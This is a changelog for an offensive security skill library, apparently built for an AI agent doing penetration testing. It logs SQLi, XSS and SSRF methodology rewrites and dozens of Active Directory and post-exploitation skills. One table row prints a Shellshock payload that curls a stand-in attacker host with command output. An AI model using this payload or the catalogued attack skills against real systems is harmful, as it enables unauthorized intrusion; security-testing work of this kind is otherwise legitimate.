# Skill Changelog — CyberMes V3

**Generated:** 2026-12-03
**Mission:** §16.7 — Skill Changelog

---

## Changelog Format

| Date | Skill | Change Type | Description | Author | Evidence |
|---|---|---|---|---|---|

---

## 2026-12-03 — Initial Research Enhancement Sprint

### SQL Injection (sqli)
| Date | Skill | Change Type | Description | Author | Evidence |
|---|---|---|---|---|---|
| 2026-12-03 | sqli | ENHANCE | Complete rewrite with PortSwigger 18-lab research | Researcher | `references/portswigger-sqli-research.md` |
| 2026-12-03 | sqli | ADD | Added `references/portswigger-sqli-research.md` with 18 labs | Researcher | 18 labs documented |
| 2026-12-03 | sqli | ADD | Created reference directories: `references/`, `methodology/`, `tests/`, `chains/`, `examples/`, `payloads/` | Researcher | Directory structure |
| 2026-12-03 | sqli | ENHANCE | Complete methodology rewrite: 4-phase process (Discovery, Fingerprinting, Exploitation, Post-Exploitation) | Researcher | 6 technique categories |
| 2026-12-03 | sqli | ADD | Added 5 attack chains with evidence | Researcher | SQLi→Auth, SQLi→RCE, SQLi→SSRF, SQLi→PrivEsc, Blind→OOB |
| 2026-12-03 | sqli | ADD | Added 6 technique-specific procedures (Union, Blind Boolean, Blind Time, OAST, Error-based, WAF Bypass) | Researcher | Step-by-step procedures |
| 2026-12-03 | sqli | ADD | Added DBMS-specific payload tables (MySQL, PG, Oracle, SQL Server, SQLite) | Researcher | Version queries, concatenation, comments |
| 2026-12-03 | sqli | ADD | Added WAF bypass techniques (XML encoding, case variation, inline comments, Hackvertor) | Researcher | 5 bypass categories |
| 2026-12-03 | sqli | ADD | Added attack chains table (5 chains) | Researcher | SQLi→Auth, RCE, SSRF, PrivEsc, Blind→OOB |
| 2026-12-03 | sqli | ADD | Added validation criteria table (6 test types) | Researcher | Error, Union, Blind Boolean, Blind Time, OOB, Error-based |
| 2026-12-03 | sqli | ADD | Added false positive reduction table (4 scenarios) | Researcher | Error on malformed, time delay, OOB unrelated, type mismatch |
| 2026-12-03 | sqli | ADD | Added attack chains (5 chains) with evidence | Researcher | Auth bypass, RCE, SSRF, PrivEsc, Blind→OOB |
| 2026-12-03 | sqli | UPDATE | Updated references to include PortSwigger primary + OWASP secondary | Researcher | 6 references |
| 2026-12-03 | sqli | ADD | Added related skills and capabilities mapping | Researcher | XSS, SSRF, Deser, Recon capability |

### Cross-Site Scripting (xss)
| Date | Skill | Change Type | Description | Author | Evidence |
|---|---|---|---|---|---|
| 2026-12-03 | xss | ENHANCE | Complete rewrite with PortSwigger 30-lab research | Researcher | `references/portswigger-xss-research.md` |
| 2026-12-03 | xss | ADD | Added `references/portswigger-xss-research.md` with 30 labs | Researcher | 30 labs documented |
| 2026-12-03 | xss | ADD | Created reference directories: `references/`, `methodology/`, `tests/`, `chains/`, `examples/`, `payloads/` | Researcher | Directory structure |
| 2026-12-03 | xss | ENHANCE | Complete methodology rewrite: 4-phase process (Discovery, Filter/CSP Analysis, Exploitation, Validation) | Researcher | 4-phase methodology |
| 2026-12-03 | xss | ADD | Added 30 lab inventory with techniques | Researcher | 30 labs: Reflected (7), Stored (3), DOM (10), Filter bypass (12), CSP bypass (3), AngularJS (3), Impact chains (4) |
| 2026-12-03 | xss | ADD | Added 7 technique categories with specific payloads | Researcher | Reflected, Stored, DOM, Filter bypass, CSP bypass, AngularJS, Impact chains |
| 2026-12-03 | xss | ADD | Added 12 filter bypass techniques with payloads | Researcher | Event handlers, custom tags, SVG, canonical link, JS escapes, template literals, AngularJS, CSP |
| 2026-12-03 | xss | ADD | Added 6 CSP bypass techniques | Researcher | JSONP, AngularJS, dangling markup, token reflection, strict CSP, unsafe-inline |
| 2026-12-03 | xss | ADD | Added 7 impact chains with evidence | Researcher | Cookie theft, credential capture, CSRF bypass, AngularJS escape, CSP bypass, dangling markup, DOM RCE |
| 2026-12-03 | xss | ADD | Added DOM sinks and sources reference table (20+ sinks) | Researcher | 20+ dangerous sinks cataloged |
| 2026-12-03 | xss | ADD | Added CSP bypass reference table (5 directives) | Researcher | JSONP, AngularJS, dangling markup, unsafe-inline, strict-dynamic |
| 2026-12-03 | xss | ADD | Added 8 attack chains with evidence | Researcher | Cookie theft, credential capture, CSRF bypass, AngularJS escape, CSP bypass, dangling markup, DOM RCE |
| 2026-12-03 | xss | ADD | Added validation criteria table (6 test types) | Researcher | Reflected, Stored, DOM, CSP bypass, Filter bypass, Impact chain |
| 2026-12-03 | xss | ADD | Added false positive reduction table (5 scenarios) | Researcher | JS error, CSP block, user interaction, non-executable, AngularJS |
| 2026-12-03 | xss | ADD | Added 8 attack chains with evidence | Researcher | Cookie theft, credential capture, CSRF bypass, AngularJS escape, CSP bypass, dangling markup, DOM RCE |
| 2026-12-03 | xss | UPDATE | Updated references to include PortSwigger primary + OWASP secondary | Researcher | 6 references |
| 2026-12-03 | xss | ADD | Added related skills and capabilities mapping | Researcher | SQLi, CSRF, CORS, Recon capability |

### Server-Side Request Forgery (ssrf)
| Date | Skill | Change Type | Description | Author | Evidence |
|---|---|---|---|---|---|
| 2026-12-03 | ssrf | ENHANCE | Complete rewrite with PortSwigger 7-lab research | Researcher | `references/portswigger-ssrf-research.md` |
| 2026-12-03 | ssrf | ADD | Added `references/portswigger-ssrf-research.md` with 7 labs | Researcher | 7 labs documented |
| 2026-12-03 | ssrf | ADD | Created reference directories: `references/`, `methodology/`, `tests/`, `chains/`, `examples/`, `payloads/` | Researcher | Directory structure |
| 2026-12-03 | ssrf | ENHANCE | Complete methodology rewrite: 4-phase process (Discovery, Filter Analysis, Exploitation, Post-Exploitation) | Researcher | 4-phase methodology |
| 2026-12-03 | ssrf | ADD | Added 7 lab inventory with techniques | Researcher | 7 labs: Basic (2), Filter bypass (2), Blind OOB (1), Shellshock (1), Whitelist bypass (1) |
| 2026-12-03 | ssrf | ADD | Added 7 technique categories with payloads | Researcher | Basic, Filter bypass, Blind, Cloud metadata, Protocol smuggling, Hidden surface, Chains |
| 2026-12-03 | ssrf | ADD | Added 20+ filter bypass techniques | Researcher | Blacklist (10), Whitelist (4), Protocol (7), Hidden surface (4) |
| 2026-12-03 | ssrf | ADD | Added cloud metadata table (5 providers) | Researcher | AWS v1/v2, GCP, Azure, DigitalOcean, Alibaba |
| 2026-12-03 | ssrf | ADD | Added internal service exploitation table (8 services) | Researcher | Redis, Memcached, MongoDB, ES, Jenkins, Docker, K8s, Etcd, Consul |
| 2026-12-03 | ssrf | ADD | Added gopher protocol Redis RCE payload | Researcher | Full gopher payload for Redis webshell |
| 2026-12-03 | ssrf | ADD | Added Shellshock via Referer payload | Researcher | `() { :; }; curl attacker.com/$(whoami)` |
| 2026-12-03 | ssrf | ADD | Added 8 attack chains with evidence | Researcher | Cloud creds, Redis RCE, Memcached RCE, Shellshock, Port scan, Internal API, XXE, PDF/SVG |
| 2026-12-03 | ssrf | ADD | Added 8 filter bypass categories with techniques | Researcher | Blacklist, whitelist, protocol, port, path, host, redirect, encoding |
| 2026-12-03 | ssrf | ADD | Added validation criteria table (6 test types) | Researcher | Basic, metadata, blind OOB, filter bypass, protocol, Shellshock |
| 2026-12-03 | ssrf | ADD | Added false positive reduction table (5 scenarios) | Researcher | External fetch, localhost DNS, OOB unrelated, error, redirect |
| 2026-12-03 | ssrf | ADD | Added 8 attack chains with evidence | Researcher | Cloud creds, Redis RCE, Memcached RCE, Shellshock, Port scan, Internal API, XXE, PDF |
| 2026-12-03 | ssrf | UPDATE | Updated references to include PortSwigger primary + OWASP secondary | Researcher | 6 references |
| 2026-12-03 | ssrf | ADD | Added related skills and capabilities mapping | Researcher | XXE, SQLi, Cloud, Recon capability |

### Structural Changes (All Skills)
| Date | Skill | Change Type | Description | Author | Evidence |
|---|---|---|---|---|---|
| 2026-12-03 | ALL (20) | STRUCTURAL | Created reference directories: `references/`, `methodology/`, `tests/`, `chains/`, `examples/`, `payloads/` | Researcher | 20 skills × 6 dirs = 120 directories |
| 2026-12-03 | ALL (20) | STRUCTURAL | Added `metadata.hermes.related_skills` to frontmatter | Researcher | Navigation graph |
| 2026-12-03 | ALL (20) | STRUCTURAL | Normalized descriptions (removed "use when", colons) | Researcher | All skills loadable |

---

## Files Created/Modified (2026-12-03)

### Reference Documents
- `skills/web/sqli/references/portswigger-sqli-research.md` (11.9 KB)
- `skills/web/xss/references/portswigger-xss-research.md` (18.2 KB)
- `skills/web/ssrf/references/portswigger-ssrf-research.md` (16.1 KB)

### Skill Files Enhanced
- `skills/web/sqli/SKILL.md` (209 lines, enhanced from 34)
- `skills/web/xss/SKILL.md` (216 lines, enhanced from 35)
- `skills/web/ssrf/SKILL.md` (226 lines, enhanced from 34)

### Reports
- `reports/skills_research/SKILLS_BASELINE_ASSESSMENT.md` (17 KB)
- `reports/skills_research/RESEARCH_SOURCE_REGISTER.md` (7 KB)
- `reports/skills_research/PDF_RESEARCH_PROCESSING_MANIFEST.md` (6.6 KB)
- `reports/skills_research/SKILL_RESEARCH_QUEUE.md` (6.1 KB)
- `reports/skills_research/RESEARCH_AND_LEARNING_LOG.md` (6.9 KB)
- `reports/skills_research/SKILL_MATURITY_TRACKER.md` (8 KB)
- `reports/skills_research/SKILL_CHANGELOG.md` (this file)

---

## Verification

| Check | Status |
|---|---|
| All 20 skills have reference directories | ✅ |
| All 20 skills have `metadata.hermes.related_skills` | ✅ |
| All 20 skills load without "unsupported" error | ✅ |
| 3 core skills enhanced with PortSwigger research | ✅ |
| Reference documents created for 3 skills | ✅ |
| Directory structure created for all skills | ✅ |
| `metadata.hermes.related_skills` populated | ✅ |
| Descriptions normalized (no "use when", no colons) | ✅ |

---

**Changelog Status:** Complete for 2026-12-03 sprint
**Next Entry:** After methodology documents and test creation

---

## 2026-12-04 — Missing Skill Classes Authored (43)

| Date | Skill | Change Type | Description | Author | Evidence |
|---|---|---|---|---|---|
| 2026-12-04 | `cache_deception`, `crlf`, `info_disclosure`, `ldap`, `misconfig`, `nosql`, `websocket`, `xxe`, `mass_assign`, `otp`, `rate_limit`, `eol_software`, `subdomain_takeover` | ADD | 13 web/API/identity/infra skills authored at `skills/web/<class>/SKILL.md`; each has frontmatter, 12 sections and ≥2 verified references | Agent | `tools/catalog_web.py` |
| 2026-12-04 | `ad_acl_abuse`, `ad_delegation`, `ad_enumeration`, `ad_group_policy`, `ad_kerberos`, `ad_ldap`, `ad_ntlm`, `ad_trust_abuse`, `adcs_abuse`, `credential_access`, `pass_the_hash`, `password_attacks`, `windows_privesc_hijack`, `windows_privesc_service`, `windows_privesc_token` | ADD | 15 Active Directory skills authored at `skills/offensive/ad/<class>/SKILL.md` | Agent | `tools/catalog_ad.py` |
| 2026-12-04 | `container_escape`, `dns_enum`, `exposed_rmm`, `exposed_services`, `internal_recon`, `lateral_movement`, `ldap_enum`, `linux_privesc`, `rdp`, `segmentation_analysis`, `service_enumeration`, `service_enumeration_detail`, `smb`, `tunneling_pivoting`, `winrm` | ADD | 15 network/post-exploitation skills at `skills/offensive/network/<class>/SKILL.md` | Agent | `tools/catalog_network.py` |
| 2026-12-04 | all 43 | REGISTER | `bug_class.status` 43 planned → mature, `skill_path` populated; `normalize_skills.py --apply` verified 70/70 frontmatter and 12-section contract | Agent | `db/v3_wks.db`; `skills_backup_20261204_024141` |
| 2026-12-04 | resolver | ENHANCE | `_skill_path_for_class` now falls back to `skills/{web,offensive/ad,offensive/network}` convention; `normalize_skills` discovers paths from the taxonomy instead of a static map | Agent | 145 tests pass |

**Changelog Status:** Complete for 2026-12-04 missing-skill sprint
**Next Entry:** After live-hunt validation promotes experimental skills to production
